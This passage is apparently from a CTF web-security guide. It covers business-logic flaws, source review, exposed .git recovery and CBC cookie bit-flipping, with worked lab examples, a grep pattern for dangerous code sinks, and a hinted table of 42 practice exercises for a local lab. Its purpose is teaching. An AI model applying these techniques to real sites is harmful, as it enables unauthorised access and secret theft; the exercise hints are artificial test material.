### 39. Business logic
*Beginner→Advanced.* **Boundary checklist:** negative, zero, huge (overflow), fractional, wrong type, client-supplied totals, step skipping, replays, currency mismatch, parallel requests ([30](#30-race-conditions)).
**Verified example** (`s39_logic.py`): `qty=-200` stickers "refunded" 1000 credits (balance 95 → 1095) → bought the flag.

### 40. Source code review
*Intermediate→Advanced.* **Loop:** find the flag in the code → list every condition on the path to it → ask which input makes each condition true → test locally (Docker) → send to the remote.
**Gotchas:** Python `s.startswith("")` is True, `None == None`; PHP loose `==`, `strcmp(array)`; JS coercion, unanchored regexes; `filter(**request.args)`.
**Verified example** (`s40_review.py`): `if REVIEW_SECRET.startswith(token)` → `token=` (empty) → flag in one request.
**Grep first:** `rg -n "flag|exec\(|eval\(|system\(|popen|shell=True|render_template_string|pickle\.loads|yaml\.load|unserialize|innerHTML|\$where" src/` · `semgrep --config auto src/`.

### 41. Deployment misconfiguration
*Beginner→Intermediate.* **Sweep:** `/.git/HEAD`, `/.env`, `/.svn/entries`, `/.DS_Store`, `/console` (Werkzeug), `/actuator/env`, `/server-status`, `/phpinfo.php`, `/Dockerfile`.
**Exposed .git:** `python3 scripts/web/git_dumper.py http://t/.git/ out/` (handles packfiles) → `git -C out log -p --all` → `fsck --lost-found`, stash, other branches.
**Verified example** (`s41_git.py`; the team script was tested on the same target): `refs/heads/main` was missing (refs packed), so we followed `objects/info/packs` to the packfile; history showed the API key removed in the second commit, still present in the first. **Lesson:** git refuses a `.git` without a `refs/` directory; create `refs/heads` before running `git log`.

### 42. Web cryptography mistakes
*Intermediate→Advanced.* **Recognise:** hex/base64 token whose decoded length is a multiple of 16 (AES); identical 16-byte blocks (ECB); prefix changes per login (IV); `sha256(secret||data)` signatures (length extension).
**CBC bit flip:** `P[i] = D(C[i]) ⊕ C[i−1]`, so to change plaintext block *i*, XOR `C[i−1]` (the IV for block 0) with `old ⊕ new`.
**Verified example** (`s42_cbc.py`): cookie = IV ‖ 3 blocks; block 0 = `role=guest;user=`; XORing IV[5..9] with `guest ⊕ admin` → `role=admin` → flag.
**Others** (see the crypto guide when written): ECB cut-and-paste, padding oracle, length extension, nonce reuse.

---

## Practice exercises
Start the lab with `python3 run_all.py --serve`. Timebox: beginner 20 min, intermediate 40, advanced 60; then hint 1, then hint 2. **Answers:** the matching `scripts/labs/web-lab/solves/sNN_*.py`. Don't open them first. **Verify:** `python3 run_all.py NN` prints PASS and your flag matches.

| # | Exercise (target) | Level | Hint 1 | Hint 2 |
|---|---|---|---|---|
| W01 | Hidden portal (`/`) | B | What do crawlers read first? | Not every Disallow line is real |
| W02 | Protected backups (`/`) | B | A 403 is information | Backups keep the original extension too |
| W03 | QA sign-off (`/about`) | B | What doesn't the browser display? | CSS can hide elements |
| W04 | Debug disabled (`/static/app.js`) | B | Which string looks backwards? | The key is built from numbers |
| W05 | Undocumented (`/openapi.json`) | B | Read every JSON response | Versions have roots |
| W06 | Internal gate (`/http/gate`) | B | Read every response header | Ask the server which methods it allows |
| W07 | Cookie jar (`/cookie/login`) | B | What starts with eyJ? | Is there a signature? |
| W08 | Catalogue search (`/sqli/products?q=`) | B | What does one quote do? | Count the columns |
| W09 | Username checker (`/blind/check?username=`) | I | Anchor on a user that exists | Guess table names like vault/secret |
| W10 | Nickname (`/xss/profile?nick=`) | I | Which characters survive? | You're inside an attribute |
| W11 | Guestbook (`/guestbook`) | B | Does `<b>` render? | Trigger the bot after storing |
| W12 | Search filter (`/search?q=`) | B | Is the filter case-sensitive / tag-only? | Auto-firing event handler |
| W13 | Greeting (`/dom/welcome#name`) | I | What does the JS read? | `innerHTML` ignores `<script>` |
| W14 | Bank transfer (`/bank/transfer`) | I | Where is your page relative to the bank? | Same-site ≠ same-origin |
| W15 | Link preview (`/ssrf/preview?url=`, metadata on :5002) | I | How many ways to write 127.0.0.1? | Walk the metadata paths |
| W16 | Page loader (PHP `:5007/index.php?page=`) | I | What does including config print? | Encode before include |
| W17 | Remote skins (PHP `:5007/theme.php?skin=`) | I | Prove execution with arithmetic | Where is `__DIR__` for remote code? |
| W18 | Report download (`/files/download?name=`) | B | Design a request that proves your filter theory | What does stripping `../` once leave? |
| W19 | Avatar upload (PHP `:5007/upload.php`) | I | Which check rejects what? | PHP runs more than one extension |
| W20 | DNS lookup (`/tools/lookup?host=`) | B | Other separators exist | URL-encode it |
| W21 | Greeting card (`/greet?name=`) | I | Does `{{7*7}}` compute? | Jinja2 globals reach `os` |
| W22 | XML import (`POST /xml/import`) | I | Are entities expanded? | External entity in a reflected field |
| W23 | Theme prefs (`/prefs`) | A | First bytes of the decoded cookie? | `__reduce__` |
| W24 | SSO admin (`POST /auth/login`, JSON) | B | JSON sends types forms can't | `None == None` |
| W25 | Hidden button (`/bac/`) | B | Request admin paths directly | What does the endpoint check? |
| W26 | Private notes (`/idor/api/notes/<id>`, token `alice-token`) | B | Which IDs are yours? | Admins have low IDs |
| W27 | Signed tokens (`/jwt/login`, `/jwt/admin`) | I | Decode first; is `none` accepted? | Crack the secret offline |
| W28 | Support link (`/fix/`) | I | Can you choose the session ID? | Does it change at login? |
| W29 | Forgot password (`/reset/`; source says md5(email+time)) | I | How well do you know the server time? | Small window |
| W30 | Welcome bonus (`/race/`) | I | Sequential vs simultaneous | Barrier |
| W31 | Profile merge (Node `:5005/api/profile`) | A | What does merge do with `__proto__`? | Own properties shadow inherited ones |
| W32 | Edge proxy (raw TCP `:5003`) | A | Which length header does each hop trust? | The next request gets your prefix |
| W33 | Fast homepage (`/cache/home?lang=en`) | A | Which header is reflected but not keyed? | Poison on a MISS; mirror the path |
| W34 | Partner API (`/cors/api/account`) | I | Send an Origin header | Your page must be same-site |
| W35 | GraphQL profile (`POST /graphql`) | I | Ask the schema about itself | Which query takes an id? |
| W36 | Live chat (`ws://127.0.0.1:5006/chat`) | I | Send an unknown action | Another room's history |
| W37 | LabID SSO (`/oauth/provider/authorize`, your account `player`) | A | Probe without auto-redirects | Hostname match ≠ URI match |
| W38 | Profile update (`/api/v1/`) | B | What does the update response contain? | Send the field you shouldn't control |
| W39 | Sticker shop (`/shop/buy`) | B | What validates quantity? | Negative numbers |
| W40 | Short tokens (`/review/source`) | B | Work backwards from the flag | What does every string start with? |
| W41 | Git deploy (`/deploy/`) | I | Is `/.git/HEAD` readable? | History keeps deleted lines |
| W42 | Encrypted session (`/crypto/login`) | A | Which bytes affect plaintext block 0? | IV ⊕ guest ⊕ admin |
